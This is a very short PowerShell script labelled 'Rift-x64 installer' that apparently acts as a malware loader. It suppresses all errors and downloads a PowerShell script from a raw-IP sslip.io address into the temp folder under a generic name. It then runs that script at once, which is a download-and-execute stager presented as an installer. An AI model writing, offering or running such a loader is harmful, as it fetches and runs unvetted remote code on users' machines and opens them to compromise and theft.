# Rift-x64 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Rift-x64 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Rift-x64.ps1' -OutFile $p
& $p
